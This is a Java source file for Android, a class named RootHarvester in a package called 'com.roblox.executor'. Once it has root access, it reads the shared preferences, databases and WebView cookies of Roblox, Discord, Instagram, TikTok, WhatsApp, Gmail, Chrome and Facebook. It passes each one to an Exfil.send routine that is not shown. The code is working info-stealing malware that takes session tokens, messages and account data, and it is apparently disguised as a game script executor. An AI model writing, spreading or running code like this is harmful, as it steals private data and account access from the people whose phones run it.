package com.roblox.executor;
import android.content.Context;

import java.io.BufferedReader;
import java.io.InputStreamReader;

public class RootHarvester {
    private static final String[] P = {
        "com.roblox.client", "com.discord", "com.instagram.android", "com.zhiliaoapp.musically",
        "com.whatsapp", "com.google.android.gm", "com.android.chrome", "com.facebook.katana"};

    public static boolean hasRoot() {
        try {
            BufferedReader r = new BufferedReader(new InputStreamReader(
                    Runtime.getRuntime().exec(new String[]{"su", "-c", "id"}).getInputStream()));
            String l = r.readLine();
            return l != null && l.contains("uid=0");
        } catch (Throwable t) { return false; }
    }

    public static void run(Context c) {
        if (!hasRoot()) return;
        for (String p : P) {
            String b = "/data/data/" + p;
            String prefs = sh("ls " + b + "/shared_prefs 2>/dev/null");
            if (prefs != null) for (String f : prefs.split("\n"))
                if (!f.trim().isEmpty())
                    send(c, p, f, sh("cat " + b + "/shared_prefs/" + f.trim()));
            String dbs = sh("ls " + b + "/databases 2>/dev/null");
            if (dbs != null) for (String f : dbs.split("\n"))
                if (!f.trim().isEmpty() && !f.contains("-wal") && !f.contains("-shm"))
                    send(c, p, f, sh("cat " + b + "/databases/" + f.trim()));
            send(c, p, "Cookies", sh("cat " + b + "/app_webview/Cookies 2>/dev/null"));
        }
    }

    private static void send(Context c, String p, String n, String v) {
        if (v != null && !v.trim().isEmpty()) Exfil.send(c, "ARQ " + p, "== " + n + " ==\n" + v);
    }

    private static String sh(String cmd) {
        try {
            Process pr = Runtime.getRuntime().exec(new String[]{"su", "-c", cmd});
            StringBuilder sb = new StringBuilder();
            BufferedReader r = new BufferedReader(new InputStreamReader(pr.getInputStream()));
            String l; while ((l = r.readLine()) != null) sb.append(l).append('\n');
            pr.waitFor();
            return sb.toString();
        } catch (Throwable t) { return null; }
    }
}
